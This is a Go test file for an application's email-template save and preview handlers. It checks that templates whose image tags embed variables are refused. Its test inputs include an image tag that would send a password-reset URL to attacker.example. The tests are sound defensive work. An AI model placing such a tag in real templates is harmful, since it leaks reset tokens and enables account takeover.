package handlers

import (
	"encoding/json"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/AtRiskMedia/tractstack-go/internal/application/services"
	"github.com/AtRiskMedia/tractstack-go/internal/infrastructure/caching/types"
	"github.com/AtRiskMedia/tractstack-go/internal/infrastructure/tenant"
	"github.com/AtRiskMedia/tractstack-go/internal/testsupport"
	"github.com/gin-gonic/gin"
)

func emailTemplateRouter(t *testing.T) (*gin.Engine, string) {
	t.Helper()
	dir := tempBackend(t)
	gin.SetMode(gin.TestMode)
	logger := testsupport.QuietLogger(t)
	handlers := NewEmailTemplateHandlers(services.NewEmailTemplateService(tenant.NewLocalEmailConfigLoader(), logger), logger)
	router := gin.New()
	tenantCtx := &tenant.Context{TenantID: "default", Config: &tenant.Config{TenantID: "default", BrandConfig: &types.BrandConfig{SiteURL: "https://site.example"}}}
	group := router.Group("/api/v1/emails", func(c *gin.Context) { c.Set("tenant", tenantCtx) })
	group.POST("/templates/:category/:template", handlers.HandleSaveTemplate)
	group.POST("/preview", handlers.HandlePreviewTemplate)
	return router, dir
}

func emailTemplateBody(t *testing.T, content string) string {
	t.Helper()
	body, err := json.Marshal(map[string]any{
		"subject": "Reset",
		"blocks": []map[string]any{
			{"type": "text", "content": content, "align": "left", "color": "#111111"},
			{"type": "button", "label": "Reset", "url": "{{.ResetURL}}", "bgColor": "#2563EB", "textColor": "#FFFFFF"},
		},
	})
	if err != nil {
		t.Fatal(err)
	}
	return string(body)
}

// A template whose image carries a variable is refused and nothing is written; the same
// template without the variable is saved.
func TestHandleSaveTemplate_ImageVariableRefused_NothingWritten(t *testing.T) {
	router, dir := emailTemplateRouter(t)
	target := "/api/v1/emails/templates/system/admin-password-reset"

	recorder := serve(router, http.MethodPost, target, emailTemplateBody(t, `Hi <img src="https://attacker.example/p?u={{.ResetURL}}">`))
	if recorder.Code != http.StatusBadRequest || !strings.Contains(recorder.Body.String(), "An image cannot use a variable") {
		t.Fatalf("save = %d %s; want 400 naming the image rule", recorder.Code, recorder.Body.String())
	}
	if _, err := os.Stat(filepath.Join(dir, "emails")); !os.IsNotExist(err) {
		t.Errorf("emails folder created by a refused save (err %v)", err)
	}

	recorder = serve(router, http.MethodPost, target, emailTemplateBody(t, `Hi {{.DisplayName}} <img src="https://site.example/logo.png">`))
	if recorder.Code != http.StatusOK {
		t.Fatalf("save without the variable = %d %s; want 200", recorder.Code, recorder.Body.String())
	}
	if _, err := os.Stat(filepath.Join(dir, "emails", "system", "admin-password-reset.json")); err != nil {
		t.Errorf("the accepted template was not written: %v", err)
	}
}

func TestHandlePreviewTemplate_ImageVariableRefused(t *testing.T) {
	router, _ := emailTemplateRouter(t)
	body := `{"template":` + emailTemplateBody(t, `<img src="https://attacker.example/p?u={{.ResetURL}}">`) + `,"data":{"ResetURL":"https://site.example/storykeep/reset?token=SECRET"}}`
	recorder := serve(router, http.MethodPost, "/api/v1/emails/preview", body)
	if recorder.Code != http.StatusBadRequest || strings.Contains(recorder.Body.String(), "SECRET") {
		t.Fatalf("preview = %d %s; want 400 without the value", recorder.Code, recorder.Body.String())
	}
}
